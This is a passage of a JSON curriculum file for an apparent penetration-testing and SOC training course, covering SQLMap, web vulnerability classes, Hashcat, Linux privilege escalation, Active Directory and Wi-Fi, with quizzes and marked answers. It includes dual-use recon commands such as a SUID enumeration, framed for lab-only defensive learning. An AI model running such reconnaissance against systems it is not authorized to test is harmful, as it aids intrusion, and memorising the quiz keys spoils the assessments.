          "theory": "SQLMap automates portions of injection testing but does not replace understanding request/parameter/database/scope. Automation may send many requests and some techniques change state. Learn help/options first and use only exact local assigned parameter.",
          "deepDive": "-u URL; -p parameter; --batch suppress prompts; --risk/--level change test breadth; --technique choose test types; --timeout/--retries bound requests. Avoid data extraction in beginner tasks.",
          "workflow": "Read help/version, define one local parameter, request ceiling, timeout, risk/level, data limit and stop condition. No other host.",
          "commands": [
            {
              "command": "sqlmap --help | head -n 35",
              "environment": "Kali terminal",
              "purpose": "Read bounded sample of SQLMap local help.",
              "options": [
                "--help usage",
                "head -n 35 limits output"
              ],
              "expected": "Help for installed version.",
              "boundary": "No target request. Active test limited to exact local route and approved task."
            }
          ],
          "practice": "Explain why dump options exceed minimum proof. Identify expected web/database log evidence and stop action.",
          "defender": "SOC inspects burst, error, param changes and data-access events.",
          "quiz": {
            "question": "Why avoid SQLMap dump in beginner lesson?",
            "choices": [
              "No traffic",
              "Extracts database contents beyond minimum proof",
              "Only version check",
              "Disables SQLi"
            ],
            "correct": 1,
            "explanation": "Prove issue with minimum access, not data extraction."
          }
        }
      ],
      "assessment": {
        "question": "How use automated injection testing?",
        "choices": [
          "Any URL",
          "Exact authorized local route with bounded options/minimum proof",
          "All options",
          "Scanner label is final"
        ],
        "correct": 1,
        "explanation": "Scope, traffic, side effects and data boundaries must be controlled."
      },
      "deliverable": "Vulnerable/fixed SQL comparison and bounded test plan."
    },
    {
      "id": "web-vulnerability-classes",
      "path": "pentest",
      "title": "XSS, command injection, uploads, SSRF and API vulnerabilities",
      "level": "Medium → Advanced",
      "duration": "14–20 h",
      "summary": "Trace untrusted input to interpretation/authorization boundary, reproduce locally, fix and retest.",
      "prerequisites": [
        "web-requests-apis",
        "web-auth-access",
        "injection-sqlmap"
      ],
      "tools": [
        "Burp",
        "OWASP WSTG",
        "curl",
        "Python"
      ],
      "sections": [
        {
          "id": "xss-output-context",
          "title": "Cross-site scripting and output context",
          "theory": "XSS occurs when untrusted data is interpreted as executable browser content in unsafe context. Risk depends on HTML text, attribute, JS, CSS or URL context. Reflected text alone is not automatically XSS.",
          "deepDive": "Use context-aware output encoding and safe templating. Avoid unsafe DOM sinks such as innerHTML. CSP is defence-in-depth, not primary fix. CyberQuest reflection preview is sandboxed and blocks scripts/network.",
          "workflow": "Inspect /lab/reflect and /fixed/reflect with harmless marker; trace output sink and add regression test.",
          "commands": [
            {
              "command": "curl -i 'http://127.0.0.1:8088/lab/reflect?name=CyberQuest-test'",
              "environment": "Kali terminal → local web lab",
              "purpose": "Send harmless marker to reflection route.",
              "options": [
                "-i status/headers",
                "quoted URL preserves query"
              ],
              "expected": "Local HTML response.",
              "boundary": "Use harmless text only; no executing scripts/external requests."
            }
          ],
          "practice": "Compare raw response/browser rendering. Explain context-specific encoder and safe rendering.",
          "defender": "SOC correlates route/parameter with WAF/app logs; literal signature may miss variants.",
          "quiz": {
            "question": "Primary XSS defence?",
            "choices": [
              "Parameterized SQL",
              "Context-aware output encoding and safe DOM APIs",
              "Change status",
              "Hide field"
            ],
            "correct": 1,
            "explanation": "Encode data for context in which browser interprets it."
          }
        },
        {
          "id": "command-upload-ssrf-api",
          "title": "Command injection, file uploads, SSRF and API controls",
          "theory": "Command injection changes commands/arguments a server executes. Upload risk depends on content validation, storage, generated names and processing. Path traversal escapes intended directory. SSRF makes a server request to a user-influenced destination. APIs must authorize objects/functions and validate schema.",
          "deepDive": "Avoid shell interpretation with argument arrays to fixed executables. Validate file content, store outside executable roots, canonicalize paths and constrain egress. SSRF defenses account for redirects and DNS resolution. APIs must enforce server-side authorization.",
          "workflow": "Review local route, trace input to command/file/network sink, identify trust boundary and add negative regression test.",
          "commands": [
            {
              "command": "python3 -c 'from pathlib import Path; root=Path(\"/tmp/cq-uploads\").resolve(); candidate=(root/\"sample.txt\").resolve(); print(candidate.is_relative_to(root))'",
              "environment": "Kali native terminal",
              "purpose": "Demonstrate path containment with pathlib.",
              "options": [
                "Path.resolve canonicalizes path",
                "is_relative_to checks resolved containment"
              ],
              "expected": "True for sample path; traversal candidates should fail.",
              "boundary": "Teaching example only; production code must assess symlinks/races/platform."
            }
          ],
          "practice": "Choose one weakness; document input/sink/missing control/minimum proof/fix/test/telemetry.",
          "defender": "SOC monitors child processes, outbound calls, uploads, traversal and cross-account API access.",
          "quiz": {
            "question": "Key command-injection defence?",
            "choices": [
              "Escape a few chars and invoke shell",
              "Avoid shell interpretation and pass validated args to fixed executable",
              "Hide errors",
              "Change port"
            ],
            "correct": 1,
            "explanation": "Avoiding shell parsing is safer than blacklisting syntax."
          }
        }
      ],
      "assessment": {
        "question": "How complete vulnerability-class module?",
        "choices": [
          "Copy scanner severity",
          "Trace input to sink, prove safely, fix root cause and retest",
          "Test public sites",
          "Collect all data"
        ],
        "correct": 1,
        "explanation": "Root-cause analysis and retesting are professional outcomes."
      },
      "deliverable": "Locally validated issue, code fix and regression test."
    },
    {
      "id": "password-auditing",
      "path": "pentest",
      "title": "Password security and offline auditing with Hashcat",
      "level": "Medium",
      "duration": "6–9 h",
      "summary": "Understand salts/KDFs and audit only hashes you generate for the lesson.",
      "prerequisites": [
        "linux-admin-ssh",
        "python-security"
      ],
      "tools": [
        "Hashcat",
        "John the Ripper",
        "Python hashlib"
      ],
      "sections": [
        {
          "id": "password-storage",
          "title": "Password hashing, salts and KDFs",
          "theory": "Passwords shouldn't be stored plaintext or as fast unsalted hashes. Use unique salts and deliberately expensive password KDFs such as Argon2id, scrypt, bcrypt or PBKDF2 with appropriate parameters. Salt is not secret and frustrates precomputed tables.",
          "deepDive": "SHA-256 alone is not a password-storage design. Hashcat mode depends on exact verifier format. Hash strings are sensitive authentication material and should be treated like credentials.",
          "workflow": "Generate verifier for an invented password, record algorithm/salt/params and compare separate salt output.",
          "commands": [
            {
              "command": "python3 -c 'import hashlib,os; p=b\"CyberQuest-training-only\"; s=os.urandom(16); print(hashlib.pbkdf2_hmac(\"sha256\",p,s,200000).hex())'",
              "environment": "Kali native terminal",
              "purpose": "Generate salted PBKDF2-HMAC-SHA256 training verifier.",
              "options": [
                "os.urandom generates random 16-byte salt",
                "pbkdf2_hmac derives verifier with SHA-256/200000 rounds",
                "hex renders bytes"
              ],
              "expected": "Hexadecimal string; subsequent runs differ.",
              "boundary": "Teaching example only; production should use maintained password hashing library and current params."
            }
          ],
          "practice": "Compare plaintext/SHA-256/bcrypt/scrypt/Argon2id. Explain which are production-ready and why.",
          "defender": "Defenders use strong KDF, MFA, breached-password controls and auth monitoring.",
          "quiz": {
            "question": "Why use unique salt?",
            "choices": [
              "Make reversible",
              "Prevent identical passwords sharing verifier and frustrate precomputation",
              "Replace MFA",
              "Encrypt usernames"
            ],
            "correct": 1,
            "explanation": "Unique salt reduces cross-account correlation/precomputation."
          }
        },
        {
          "id": "offline-audit-boundaries",
          "title": "Offline auditing and online guessing distinction",
          "theory": "Offline auditing compares candidates to copied verifier data without login attempts. Online guessing interacts with live auth and can trigger lockout/load/alerts. Possession of hash does not grant permission.",
          "deepDive": "Hashcat -m chooses hash mode, -a attack mode, -I lists devices. Use tiny learner-created wordlist. Never production hashes, leaked lists or recovered passwords against real accounts.",
          "workflow": "Inspect version/device info, make tiny local wordlist, audit only generated verifier and record format/runtime/result.",
          "commands": [
            {
              "command": "hashcat -I",
              "environment": "Kali native terminal",
              "purpose": "List available compute devices.",
              "options": [
                "-I device/backend information"
              ],
              "expected": "CPU/GPU details depend on drivers.",
              "boundary": "Read-only; only audit hashes you generated/are explicitly authorized to test."
            }
          ],
          "practice": "Submit lab-only audit record with owner/scope/format/mode/test set/runtime/limits. Never reuse recovered secret.",
          "defender": "SOC distinguishes offline audit from online patterns, later success, reset/MFA changes.",
          "quiz": {
            "question": "Offline vs online guessing?",
            "choices": [
              "Offline submits login",
              "Offline tests copied verifier; online interacts with service",
              "Offline proves ownership",
              "Identical"
            ],
            "correct": 1,
            "explanation": "Operational risks differ; both need authorization."
          }
        }
      ],
      "assessment": {
        "question": "What credential material is appropriate?",
        "choices": [
          "Production hashes",
          "Hashes generated by learner for this exercise",
          "Public breached hashes",
          "Any hash found"
        ],
        "correct": 1,
        "explanation": "Use only self-generated or explicitly authorized data."
      },
      "deliverable": "Offline audit record with learner-generated verifier."
    },
    {
      "id": "linux-privilege",
      "path": "pentest",
      "title": "Linux privilege escalation assessment and hardening",
      "level": "Medium",
      "duration": "8–12 h",
      "summary": "Enumerate a disposable Linux target, validate SUID/capabilities/sudo/service paths and apply reversible fixes.",
      "prerequisites": [
        "linux-admin-ssh",
        "bash-automation",
        "assessment-setup"
      ],
      "tools": [
        "find",
        "sudo",
        "getcap",
        "getfacl",
        "systemctl",
        "auditd"
      ],
      "sections": [
        {
          "id": "local-enumeration",
          "title": "Users, sudo, SUID, capabilities and writable paths",
          "theory": "Enumeration begins with identity/groups, sudo policy, processes, services, sockets, mounts, scheduled tasks, SUID/SGID and capabilities. A SUID bit or capability is a lead, not proof.",
          "deepDive": "Validate owner/mode/parent directories/binary/version/invocation and whether untrusted user can modify any path. Automated enumeration is noisy; understand each result.",
          "workflow": "Connect to private Linux VM standard user. Record id/sudo -l. Inventory SUID and capabilities in guest; inspect tasks.",
          "commands": [
            {
              "command": "find / -type f -perm -4000 -printf '%m %u:%g %p\\n' 2>/dev/null",
              "environment": "Disposable Linux target VM",
              "purpose": "List SUID files and owner/mode/path.",
              "options": [
                "-type f regular files",
                "-perm -4000 SUID bit",
                "-printf output format",
                "2>/dev/null hides traversal permission messages"
              ],
              "expected": "Paths vary with packages.",
              "boundary": "Run only inside disposable target. Do not modify files during discovery."
            }
          ],
          "practice": "Build candidate table with path/owner/mode/parent/identity/proof/confidence/fix. Preserve original output.",
          "defender": "SOC monitors SUID/capability changes, sudo edits, service/task mods and process ancestry.",
          "quiz": {
            "question": "Why isn't SUID inventory proof of escalation?",
            "choices": [
              "SUID never matters",
              "Program/execution path must show unsafe privilege boundary",
              "Every SUID malware",
              "Only ports matter"
            ],
            "correct": 1,
            "explanation": "Risk depends on program, permissions and context."
          }
        },
        {
          "id": "remediation-retest",
          "title": "Least privilege remediation and verification",
          "theory": "Fix the precise trust failure with smallest reversible change: correct owner/mode, remove unjustified capability, narrow sudo, separate service identity, protect task script/config.",
          "deepDive": "Snapshot and record ACL/service state. Change one item, verify required service, repeat original proof as same low-privileged user, inspect telemetry. Avoid blanket recursive chmod or deleting unknown files.",
          "workflow": "Snapshot guest, record state, apply one correction, repeat test as same user, verify service.",
          "commands": [
            {
              "command": "stat -c '%A %a %U:%G %n' /opt/cyberquest-lab/check.sh; systemctl is-active cyberquest-lab.service",
              "environment": "Disposable Linux target VM",
              "purpose": "Inspect lab script metadata and service state.",
              "options": [
                "stat -c formatted metadata",
                "%A symbolic, %a octal, %U:%G owner/group",
                "systemctl is-active reports state"
              ],
              "expected": "Metadata and active/inactive if lab configured.",
              "boundary": "Path is illustrative and guest-specific. Do not modify Kali host services."
            }
          ],
          "practice": "Write before/after record with snapshot, owner, state, change, proof, service health and rollback.",
          "defender": "SOC detects the original behaviour plus remediation changes; test benign admin activity for false positives.",
          "quiz": {
            "question": "How verify privilege fix?",
            "choices": [
              "Assume chmod worked",
              "Repeat same test as same low-privilege user and verify service",
              "Reinstall Kali",
              "Delete logs"
            ],
            "correct": 1,
            "explanation": "Retest security property and function."
          }
        }
      ],
      "assessment": {
        "question": "Safest privilege workflow?",
        "choices": [
          "Modify system during enumeration",
          "Snapshot/read-only enumerate/validate/targeted fix/retest",
          "Run everything root",
          "Disable audit"
        ],
        "correct": 1,
        "explanation": "Read-only discovery and reversible fixes reduce risk."
      },
      "deliverable": "Before/after privilege review."
    },
    {
      "id": "active-directory-testing",
      "path": "pentest",
      "title": "Active Directory assessment and attack-path validation",
      "level": "Medium → Hard",
      "duration": "12–18 h",
      "summary": "Assess identity, LDAP, Kerberos, service accounts, delegation and ACLs only inside private CyberQuest AD lab.",
      "prerequisites": [
        "windows-ad-foundations",
        "assessment-setup"
      ],
      "tools": [
        "PowerShell",
        "BloodHound CE",
        "Impacket",
        "LDAP tools",
        "Event Viewer"
      ],
      "sections": [
        {
          "id": "ad-enumeration",
          "title": "Domain enumeration and effective permissions",
          "theory": "AD enumeration maps users/computers/groups/sessions/SPNs/GPOs/trusts/object permissions. Begin with current identity and read-only collection. Understand which principal can access/change a resource and why.",
          "deepDive": "LDAP reads directory objects; Kerberos authenticates with tickets. Nested groups, ACLs and delegation shape access. BloodHound graph may be stale/incomplete; validate effective permissions before considering path exploitable.",
          "workflow": "Verify private domain/network, collect current identity and read-only domain audit, review one relationship and validate ACL.",
          "commands": [
            {
              "command": "whoami /all; nltest /dsgetdc:cyberquest.test",
              "environment": "Windows AD lab client",
              "purpose": "Inspect token and discover private DC.",
              "options": [
                "whoami /all current groups/privileges",
                "nltest /dsgetdc locates domain controller"
              ],
              "expected": "Identity/DC details if configured.",
              "boundary": "Use private CyberQuest domain only."
            }
          ],
          "practice": "Create identity inventory and one access-path graph. Document each relationship's source and freshness.",
          "defender": "SOC correlates directory query/group changes/logons/Kerberos with DC and endpoint telemetry.",
          "quiz": {
            "question": "Why is directory graph a lead, not proof?",
            "choices": [
              "Decoration",
              "Collection may be stale and permissions need validation",
              "Proves malicious intent",
              "Removes need logs"
            ],
            "correct": 1,
            "explanation": "Validate current permissions and scope."
          }
        },
        {
          "id": "kerberos-acls-remediation",
          "title": "Kerberos, delegation, ACLs and defensive corrections",
          "theory": "AD risks include excessive membership, weak service credentials, unsafe delegation, exposed credentials, permissive ACLs, certificate template misconfiguration and risky trusts. Risk often comes from chained relationships.",
          "deepDive": "Understand SPNs, ticket lifetimes, delegation, DACL inheritance and trust direction. Validate one documented lab weakness. Avoid persistence/movement beyond task. Remediate and re-audit while preserving domain function.",
          "workflow": "Choose one documented weak lab config, record object/effective permission, minimum validation, correct setting and rerun audit.",
          "commands": [
            {
              "command": "Get-WinEvent -LogName Security -MaxEvents 20 | Select-Object TimeCreated,Id,ProviderName,Message",
              "environment": "Windows AD domain controller PowerShell",
              "purpose": "Read bounded Security event sample.",
              "options": [
                "-LogName Security channel",
                "-MaxEvents 20 bounded",
                "Select-Object properties"
              ],
              "expected": "Events depend on lab activity/audit policy.",
              "boundary": "Do not clear logs; use permitted private-lab account."
            }
          ],
          "practice": "Write before/after finding with object/principal/permission/proof/remediation/events/retest.",
          "defender": "SOC monitors privileged group/delegation/certificate/remote logon/service account changes.",
          "quiz": {
            "question": "What demonstrates AD fix?",
            "choices": [
              "Tool no warning",
              "Unintended permission removed while domain function works",
              "DC powers off",
              "Logs clear"
            ],
            "correct": 1,
            "explanation": "Verify security property and business function."
          }
        }
      ],
      "assessment": {
        "question": "What is required before AD testing?",
        "choices": [
          "Domain reachable",
          "Private isolated domain, lab scope and recovery plan",
          "Domain Admin account",
          "SOC disabled"
        ],
        "correct": 1,
        "explanation": "AD changes affect shared identity systems."
      },
      "deliverable": "AD identity review and detection/remediation report."
    },
    {
      "id": "wireless-assessment",
      "path": "pentest",
      "title": "Wireless security assessment and Wi-Fi hardening",
      "level": "Medium",
      "duration": "8–12 h",
      "summary": "Understand 802.11/WPA2/WPA3/WPS/enterprise authentication using owned equipment and non-disruptive methods.",
      "prerequisites": [
        "networking-foundations",
        "assessment-setup"
      ],
      "tools": [
        "iw",
        "nmcli",
        "Wireshark",
        "Kismet",
        "Aircrack-ng"
      ],
      "sections": [
        {
          "id": "wifi-architecture",
          "title": "802.11, authentication and encryption",
          "theory": "Wi-Fi is shared radio medium. Stations authenticate/associate with AP; AP bridges to wired network. WPA2/WPA3 protect link; 802.1X/EAP supports enterprise authentication. WPS is separate convenience feature that may increase attack surface.",
          "deepDive": "Differentiate open, PSK and enterprise networks. Understand SSID, BSSID, channel, band, signal, management/data frames and client isolation. Radio captures may expose sensitive activity; only monitor owned AP/clients.",
          "workflow": "Inspect wireless adapter and identify only your own AP; record security mode/channel; inspect router firmware and WPS setting.",
          "commands": [
            {
              "command": "nmcli -f IN-USE,SSID,BSSID,CHAN,SECURITY,SIGNAL dev wifi list",
              "environment": "Kali terminal with your own adapter",
              "purpose": "List visible APs and advertised security fields.",
              "options": [
                "-f selects columns",
                "IN-USE active",
                "SSID/BSSID identifiers",
                "CHAN/SECURITY/SIGNAL channel/security/signal"
              ],
              "expected": "Nearby APs depend on location/adapter.",
              "boundary": "Do not publish neighbours' SSIDs/BSSIDs or interact with networks you don't own."
            }
          ],
          "practice": "Write inventory for owned AP: model/firmware/mode/WPS/management/guest isolation/update date.",
          "defender": "SOC monitors rogue APs, auth failures, association/disassociation and controller events.",
          "quiz": {
            "question": "What does SSID identify?",
            "choices": [
              "Password",
              "Advertised wireless network name",
              "Public IP",
              "Encryption key"
            ],
            "correct": 1,
            "explanation": "SSID is network name; BSSID identifies AP radio."
          }
        },
        {
          "id": "wifi-hardening-retest",
          "title": "WPS, WPA2/WPA3, enterprise Wi-Fi and remediation",
          "theory": "Assessment compares real configuration to policy. Disable WPS if unnecessary; prefer WPA3 or WPA2-AES; maintain firmware; protect management; use guest/client isolation; validate EAP server certs in enterprise deployments.",
          "deepDive": "Do not disrupt clients or harvest credentials as beginner shortcut. Use passive inspection/router owner settings. Record authentication/cipher/firmware/management evidence. Retest after changes.",
          "workflow": "Review router as owner, verify WPS, encryption, firmware, guest isolation and management controls.",
          "commands": [
            {
              "command": "iw dev",
              "environment": "Kali native terminal with owned adapter",
              "purpose": "List wireless devices/interfaces.",
              "options": [
                "iw dev displays wireless device/interface details"
              ],
              "expected": "One or more interfaces; none if adapter absent.",
              "boundary": "Read-only. Do not enable injection or interfere with other networks."
            }
          ],
          "practice": "Submit AP checklist showing direct evidence, inferred configuration, excluded tests and retest.",
          "defender": "SOC monitors controller auth and config changes; radio visibility depends on vantage point.",
          "quiz": {
            "question": "Responsible beginner Wi-Fi assessment?",
            "choices": [
              "Deauth nearby users",
              "Inventory owned AP/security/WPS/firmware/isolation",
              "Capture neighbour traffic",
              "Try public hotspot passwords"
            ],
            "correct": 1,
            "explanation": "Owner-authorized passive inventory is useful and non-disruptive."
          }
        }
      ],
      "assessment": {
        "question": "What makes Wi-Fi test in-scope?",
        "choices": [
          "Signal visible",
          "You own or have explicit permission for AP/clients/method",
          "Private IP",
          "Open network"
        ],
        "correct": 1,
        "explanation": "Radio visibility does not grant permission."
      },
      "deliverable": "Owner-authorized AP inventory and hardening plan."
    },
    {
      "id": "pentest-reporting",
      "path": "pentest",
      "title": "Professional penetration-test reporting and retesting",
      "level": "Intermediate",
      "duration": "8–12 h",
      "summary": "Produce client-ready report with scope, method, validated findings, risk rationale, remediation, limitations and retest.",
      "prerequisites": [
        "pentest-methodology",
        "nmap-enumeration",
        "web-vulnerability-classes"
      ],
      "tools": [
        "Markdown",
        "CVSS",
        "NVD",
        "CISA KEV",
        "Git"
      ],
      "sections": [
        {
          "id": "finding-quality",
          "title": "Finding quality, severity and business impact",
          "theory": "A finding describes reproducible security property failure, not tool alert. Include affected asset, preconditions, explanation, evidence, impact, remediation and references. Severity explains exploitability and impact, contextualized to asset exposure and business.",
          "deepDive": "CVSS is structured severity; organizational risk also depends on exposure, criticality, known exploitation and controls. Use IDs, confidence and limitations. Redact credentials/cookies/personal data.",
          "workflow": "Select local validated issue. Write title, asset, preconditions, minimal reproduction, impact and remediation. Ask peer to reproduce.",
          "commands": [
            {
              "command": "sha256sum ~/cyberquest-engagement/raw/*",
              "environment": "Kali terminal",
              "purpose": "Hash raw engagement files.",
              "options": [
                "sha256sum digest each matched file"
              ],
              "expected": "Digest/path per input.",
              "boundary": "Use lab-only data. Keep manifest/raw evidence private."
            }
          ],
          "practice": "Submit technical finding and executive summary; reviewer reproduces without asking for missing command/account.",
          "defender": "SOC handoffs include timeline/evidence/confidence/actions/residual risk.",
          "quiz": {
            "question": "How describe unvalidated impact?",
            "choices": [
              "Confirmed compromise",
              "Potential impact with missing validation stated",
              "Critical breach without proof",
              "No risk"
            ],
            "correct": 1,
            "explanation": "Claims must match evidence."
          }
        },
        {
          "id": "retest-client-communication",
          "title": "Retest, residual risk and responsible communication",
          "theory": "Retest repeats original condition after remediation and verifies both security property and service function. Use same asset, role, request and method. A fix can reduce risk without solving every related weakness.",
          "deepDive": "Results may be fixed/partial/not fixed/unable. Do not expand scope. Communicate owner/deadline/dependencies and verification steps rather than blame.",
          "workflow": "Repeat exact local test after fix; record account/asset/request/tool; verify service/log health; state residual risk.",
          "commands": [
            {
              "command": "date -Is; git status --short",
              "environment": "Kali report workspace",
              "purpose": "Record time and identify uncommitted report files.",
              "options": [
                "date -Is timestamp with offset",
                "git status --short lists working tree changes"
              ],
              "expected": "Timestamp and modified/untracked files.",
              "boundary": "Never commit customer data, credentials or private keys."
            }
          ],
          "practice": "Final report includes finding ID, retest state, residual risk, owner, due date and lessons learned.",
          "defender": "SOC shares timeline while preserving role-specific evidence/ownership.",
          "quiz": {
            "question": "What proves remediation is complete?",
            "choices": [
              "Developer says done",
              "Original test repeated; security control works and service is healthy",
              "Scanner removed",
              "Server rebooted"
            ],
            "correct": 1,
            "explanation": "Retest original property and required function."
          }
        }
      ],
      "assessment": {
        "question": "Strongest assessment deliverable?",
        "choices": [
          "Tool names",
          "Scoped reproducible report with findings/fixes/retest/limits",
          "Nmap screenshot",
          "Unsupported severity ranking"
        ],
        "correct": 1,
        "explanation": "Professional report connects evidence to actions."
      },
      "deliverable": "Client-style report and retest evidence."
    },
    {
      "id": "soc-operations",
      "path": "soc",
      "title": "SOC operations, alert triage and incident handling",
      "level": "Fundamental",
      "duration": "6–9 h",
      "summary": "Understand alert queues, validation, severity, case handling, escalation and incident response phases.",
      "prerequisites": [
        "security-foundations",
        "networking-foundations"
      ],
      "tools": [
        "Wazuh",
        "Elastic Security",
        "Splunk",
        "NIST SP 800-61"
      ],
      "sections": [
        {
          "id": "alert-validation",
          "title": "Alert validation, context and triage",
          "theory": "An alert identifies a pattern requiring review; it doesn't prove malicious activity. Analysts validate raw events, asset criticality, user context, changes, telemetry and alternative explanations. Outcomes include true positive, false positive, benign true positive and inconclusive.",
          "deepDive": "Triage record includes alert/source, time/timezone, host/user, src/dst, rule logic, evidence, severity rationale, prior cases, gaps and next action. Severity is priority, not proof.",
          "workflow": "Open lab alert, inspect raw event/rule, identify host/user/source/time and correlate adjacent events.",
          "commands": [
            {
              "command": "sudo journalctl -u ssh --since '1 hour ago' --no-pager | tail -n 30",
              "environment": "Linux SOC lab endpoint",
              "purpose": "Read bounded sample of recent SSH events.",
              "options": [
                "-u SSH unit",
                "--since lower time bound",
                "--no-pager direct output",
                "tail -n 30 last 30 lines"
              ],
              "expected": "Log lines if endpoint has SSH activity.",
              "boundary": "Use own lab and redact account/IP information."
            }
          ],
          "practice": "Complete triage note with facts, alternatives, evidence, confidence, gaps and escalation.",
          "defender": "Pentest activity can be purple-team scenario, but SOC validates rather than assuming benign.",
          "quiz": {
            "question": "What is a SIEM alert?",
            "choices": [
              "Confirmed breach",
              "Signal needing validation and context",
              "Forensic conclusion",
              "Instruction to isolate all"
            ],
            "correct": 1,
            "explanation": "Rules identify patterns; analyst establishes meaning."
          }
        },
        {
          "id": "incident-lifecycle",
          "title": "Incident lifecycle, evidence and escalation",
          "theory": "Incident response includes preparation, detection/analysis, containment, eradication, recovery and lessons learned. NIST SP 800-61 Rev. 3 integrates response with risk management. Account revocation, endpoint isolation and service shutdown need authority and business consideration.",
          "deepDive": "Preserve evidence by policy. Record who approved action, time, asset and effect. Escalate based on impact/privilege/exposure/data/uncertainty. Don't wipe/power off systems without evidence plan.",
          "workflow": "Build timeline from lab data, identify volatile/persistent evidence, establish containment authority and prepare handoff.",
          "commands": [
            {
              "command": "sha256sum labs/professional-evidence/IR-2026-014/logs/auth.log",
              "environment": "Kali SOC workspace",
              "purpose": "Hash supplied incident-training log.",
              "options": [
                "sha256sum computes SHA-256"
              ],
              "expected": "Digest/path.",
              "boundary": "Repository case uses synthetic identities/events; not actual live breach."
            }
          ],
          "practice": "Write response plan for suspicious auth with detection, validation, scope, evidence, containment approval, recovery and communication.",
          "defender": "Pentester supplies source/time/target for exercise; SOC preserves evidence independently.",
          "quiz": {
            "question": "Which action is containment?",
            "choices": [
              "Delete logs",
              "Limit harm with approved documented measure",
              "Publish case",
              "Assume recovery done"
            ],
            "correct": 1,
            "explanation": "Containment limits harm and must be documented."
          }
        }
      ],
      "assessment": {
        "question": "What does a useful SOC handoff contain?",
        "choices": [
          "Alert title only",
          "Facts, timeline, evidence, actions, open questions and next owner",
          "Severity colour",
          "Analyst opinion"
        ],
        "correct": 1,
        "explanation": "Handoff supports continuity and separates evidence from interpretation."
      },
      "deliverable": "Triage worksheet, timeline and escalation decision."
    },
    {
      "id": "soc-linux-telemetry",
      "path": "soc",
      "title": "Linux logs, journald, auditd and privilege monitoring",
      "level": "Easy → Medium",
      "duration": "8–12 h",
      "summary": "Understand Linux log sources, time, authentication, audit records, services and collection gaps.",
      "prerequisites": [
        "linux-fundamentals",
        "linux-admin-ssh"
      ],
      "tools": [
        "journalctl",
        "auth.log",
        "auditd",
        "ausearch",
        "ss",
        "jq"
      ],
      "sections": [
        {
          "id": "linux-log-sources",
          "title": "Linux logging sources, timestamps and retention",
          "theory": "Linux telemetry appears in journald, syslog, auth, audit, package and application logs. Paths vary. Time interpretation requires timezone/NTP. Rotation archives records.",
          "deepDive": "Record host/OS/timezone/clock/boot ID/source/path/owner/retention/collector. journalctl -o json outputs structured events. Missing events may be disabled source, permissions, rotation or forwarder failure.",
          "workflow": "Check time, inspect SSH journal, inspect auth-log rotation, compare source and collector and record gaps.",
          "commands": [
            {
              "command": "timedatectl status; sudo journalctl -u ssh --since '24 hours ago' -o json --no-pager | head -n 3",
              "environment": "Linux SOC lab endpoint",
              "purpose": "Inspect time and bounded structured SSH events.",
              "options": [
                "timedatectl time/sync",
                "-u unit",
                "--since bound",
                "-o json structured",
                "--no-pager plain",
                "head -n 3 bound"
              ],
              "expected": "Time status and events depend on config/activity.",
              "boundary": "Read-only and redact account/host details."
            }
          ],
          "practice": "Source inventory: event type/path/timezone/retention/collector/permissions/gaps.",
          "defender": "Pentest actions map to auth/process/network/service events actually available.",
          "quiz": {
            "question": "No SSH failures appear. Conclusion?",
            "choices": [
              "No attempts",
              "Safe host",
              "Verify logging/retention/forwarder/alternate sources",
              "Delete logs"
            ],
            "correct": 2,
            "explanation": "Missing telemetry is not proof of absence."
          }
        },
        {
          "id": "auditd-privilege",
          "title": "auditd, file changes and privilege transitions",
          "theory": "Linux Audit records selected syscalls/security actions. Broad rules can create high event volume. File integrity monitoring adds a separate view of sensitive-path changes.",
          "deepDive": "Inspect existing rules/service before additions. Use one test path in disposable guest; generate harmless event, inspect and remove the rule. Don't weaken audit on production.",
          "workflow": "Check auditd state/rules, create harmless file event in guest, query record and document visibility.",
          "commands": [
            {
              "command": "systemctl status auditd --no-pager; sudo ausearch -ts recent -i | tail -n 20",
              "environment": "Disposable Linux SOC VM",
              "purpose": "Inspect audit daemon and bounded recent interpreted records.",
              "options": [
                "systemctl status service",
                "--no-pager direct",
                "ausearch -ts recent time selector",
                "-i interpret fields",
                "tail -n 20 bound"
              ],
              "expected": "Status/events if configured.",
              "boundary": "Use guest; don't change Kali host audit for first exercise."
            }
          ],
          "practice": "Create narrow audit rule, generate harmless event, inspect and remove. Record what it misses.",
          "defender": "Detect sudo/SUID/capability/service/task changes; tune benign admin activity.",
          "quiz": {
            "question": "Trade-off of broad audit rules?",
            "choices": [
              "No storage",
              "High volume and possible performance impact",
              "Disable all logs",
              "Only DNS"
            ],
            "correct": 1,
            "explanation": "Visibility has storage/performance costs."
          }
        }
      ],
      "assessment": {
        "question": "Linux privilege detection should include?",
        "choices": [
          "Process name only",
          "Identity, ancestry, permission change, time and context",
          "CPU only",
          "Port only"
        ],
        "correct": 1,
        "explanation": "Privilege behaviour needs identity and system context."
      },
      "deliverable": "Linux source inventory and audit test."
    },
    {
      "id": "soc-windows-telemetry",
      "path": "soc",
      "title": "Windows Event Logs, PowerShell logging and Sysmon",
      "level": "Easy → Medium",
      "duration": "10–14 h",
      "summary": "Investigate Security/System/PowerShell and Sysmon process/network/file telemetry.",
      "prerequisites": [
        "windows-ad-foundations"
      ],
      "tools": [
        "Event Viewer",
        "Get-WinEvent",
        "Sysmon",
        "WEC",
        "Wazuh"
      ],
      "sections": [
        {
          "id": "windows-event-channels",
          "title": "Security, System and PowerShell event channels",
          "theory": "Windows logs are structured records. Security events depend on audit policy; System covers OS/services/drivers; PowerShell logging can capture scripts when enabled. IDs need provider, schema, fields and surrounding events.",
          "deepDive": "Query narrow windows. Inspect computer/provider/id/time/account/logon type/process/target. Verify OS version and audit configuration. Never clear logs during practice.",
          "workflow": "Read bounded Security log, generate known benign logon and one failed lab login, inspect fields.",
          "commands": [
            {
              "command": "Get-WinEvent -FilterHashtable @{LogName='Security'; Id=4625; StartTime=(Get-Date).AddHours(-2)} -MaxEvents 20",
              "environment": "Windows SOC lab PowerShell",
              "purpose": "Query recent failed logons in two-hour window.",
              "options": [
                "-FilterHashtable provider-side filters",
                "Id 4625 commonly failed login; validate schema",
                "StartTime lower boundary",
                "-MaxEvents 20 bounded"
              ],
              "expected": "Records depend on audit policy/activity; inspect status/logon type.",
              "boundary": "Private lab only; don't clear or export unrelated logs."
            }
          ],
          "practice": "Group failed events by account/source. Record first/last times and service-account/VPN false positives.",
          "defender": "Pair password/AD tests with Windows event review.",
          "quiz": {
            "question": "Why is Event ID alone insufficient?",
            "choices": [
              "IDs random",
              "Meaning depends on fields/provider/audit/correlation",
              "Logs can't be searched",
              "All events malicious"
            ],
            "correct": 1,
            "explanation": "ID is only one part of the event."
          }
        },
        {
          "id": "sysmon-process-network",
